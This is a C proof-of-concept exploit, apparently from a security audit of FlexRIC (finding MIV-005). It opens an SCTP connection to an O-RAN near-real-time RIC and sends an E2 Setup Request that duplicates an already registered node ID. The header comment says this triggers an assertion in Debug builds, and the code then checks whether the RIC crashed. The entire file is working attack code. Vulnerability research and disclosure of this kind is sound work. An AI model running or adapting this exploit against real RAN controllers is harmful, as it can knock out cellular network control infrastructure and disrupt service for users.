/* PoC: Duplicate E2 Node ID (MIV-005 / missing_identity_validation)
 *
 * The emulator agent already registered with NB_ID=1. This PoC
 * sends a second E2 Setup Request with the same identity.
 * In Debug builds the RIC asserts on the duplicate node.
 *
 * Compile:
 *   gcc-10 -g -O0 -I$FLEXRIC/src/lib/e2ap/v2_03/ie/asn \
 *     duplicate_e2_setup.c -o poc_dup_e2 \
 *     $FLEXRIC/build/src/ric/libnear_ric.a -lsctp -lpthread -ldl -lm
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/sctp.h>

#include "E2AP-PDU.h"
#include "InitiatingMessage.h"
#include "ProtocolIE-Field.h"
#include "GlobalE2node-ID.h"
#include "GlobalE2node-gNB-ID.h"
#include "RANfunction-Item.h"

#define TARGET_IP   "127.0.0.1"
#define TARGET_PORT 36421
#define E2AP_PPID   18

int main(void)
{
    int fd, ret;
    struct sockaddr_in addr;

    printf("[poc] Duplicate E2 Node ID (NB_ID=1, same as emu_agent_gnb)\n");

    fd = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
    if (fd < 0) { perror("socket"); return 1; }

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(TARGET_PORT);
    inet_pton(AF_INET, TARGET_IP, &addr.sin_addr);

    if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("connect");
        close(fd);
        return 1;
    }
    printf("[poc] Connected to RIC.\n");

    /* Build E2 Setup Request with NB_ID=1 (same as emu_agent_gnb) */
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_initiatingMessage;
    pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
    InitiatingMessage_t *im = pdu.choice.initiatingMessage;
    im->procedureCode = 1;
    im->criticality = 0;
    im->value.present = InitiatingMessage__value_PR_E2setupRequest;
    E2setupRequest_t *req = &im->value.choice.E2setupRequest;

    /* TransactionID */
    E2setupRequestIEs_t *ie1 = calloc(1, sizeof(*ie1));
    ie1->id = 49;
    ie1->criticality = 0;
    ie1->value.present = E2setupRequestIEs__value_PR_TransactionID;
    ie1->value.choice.TransactionID = 42;
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie1);

    /* GlobalE2node-ID: gNB, PLMN=505-01, NB_ID=1 (same as emu_agent_gnb) */
    E2setupRequestIEs_t *ie2 = calloc(1, sizeof(*ie2));
    ie2->id = 3;
    ie2->criticality = 0;
    ie2->value.present = E2setupRequestIEs__value_PR_GlobalE2node_ID;
    GlobalE2node_ID_t *gid = &ie2->value.choice.GlobalE2node_ID;
    gid->present = GlobalE2node_ID_PR_gNB;
    gid->choice.gNB = calloc(1, sizeof(GlobalE2node_gNB_ID_t));

    /* PLMN = 505-01 */
    gid->choice.gNB->global_gNB_ID.plmn_id.buf = calloc(3, 1);
    gid->choice.gNB->global_gNB_ID.plmn_id.size = 3;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[0] = 0x05;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[1] = 0xf5;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[2] = 0x01;

    /* gNB ID = 1, 28 bits */
    gid->choice.gNB->global_gNB_ID.gnb_id.present = GNB_ID_Choice_PR_gnb_ID;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf = calloc(4, 1);
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.size = 4;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.bits_unused = 4;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[0] = 0x00;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[1] = 0x00;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[2] = 0x00;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[3] = 0x10;

    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie2);

    /* RANfunctions-List (one KPM entry) */
    E2setupRequestIEs_t *ie3 = calloc(1, sizeof(*ie3));
    ie3->id = 10;
    ie3->criticality = 0;
    ie3->value.present = E2setupRequestIEs__value_PR_RANfunctions_List;

    RANfunction_ItemIEs_t *rf = calloc(1, sizeof(*rf));
    rf->id = 8;
    rf->criticality = 0;
    rf->value.present = RANfunction_ItemIEs__value_PR_RANfunction_Item;
    rf->value.choice.RANfunction_Item.ranFunctionID = 148;
    rf->value.choice.RANfunction_Item.ranFunctionRevision = 0;
    const char *oid = "1.3.6.1.4.1.53148.1.2.2.2";
    rf->value.choice.RANfunction_Item.ranFunctionOID.buf = (uint8_t *)strdup(oid);
    rf->value.choice.RANfunction_Item.ranFunctionOID.size = strlen(oid);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf = calloc(1, 1);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.size = 1;
    ASN_SEQUENCE_ADD(&ie3->value.choice.RANfunctions_List.list, rf);
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie3);

    /* Encode and send */
    uint8_t buf[4096];
    asn_enc_rval_t er = asn_encode_to_buffer(
        NULL, ATS_ALIGNED_BASIC_PER, &asn_DEF_E2AP_PDU, &pdu, buf, sizeof(buf));
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);

    if (er.encoded < 0) {
        fprintf(stderr, "[poc] Encoding failed\n");
        close(fd);
        return 1;
    }
    printf("[poc] Encoded E2 Setup: %zd bytes\n", er.encoded);

    ret = sctp_sendmsg(fd, buf, (size_t)er.encoded,
                       NULL, 0, htonl(E2AP_PPID), 0, 0, 0, 0);
    if (ret < 0) { perror("sctp_sendmsg"); close(fd); return 1; }
    printf("[poc] Sent duplicate E2 Setup Request.\n");

    usleep(2000000);

    /* Check for response */
    unsigned char rbuf[4096];
    struct sctp_sndrcvinfo sinfo;
    int flags = 0;
    ret = sctp_recvmsg(fd, rbuf, sizeof(rbuf), NULL, NULL, &sinfo, &flags);
    if (ret > 0) {
        printf("[poc] Got %d bytes response (RIC may still be alive).\n", ret);
    } else {
        printf("[poc] No response (RIC may have crashed).\n");
    }

    close(fd);
    printf("[poc] Done.\n");
    return 0;
}
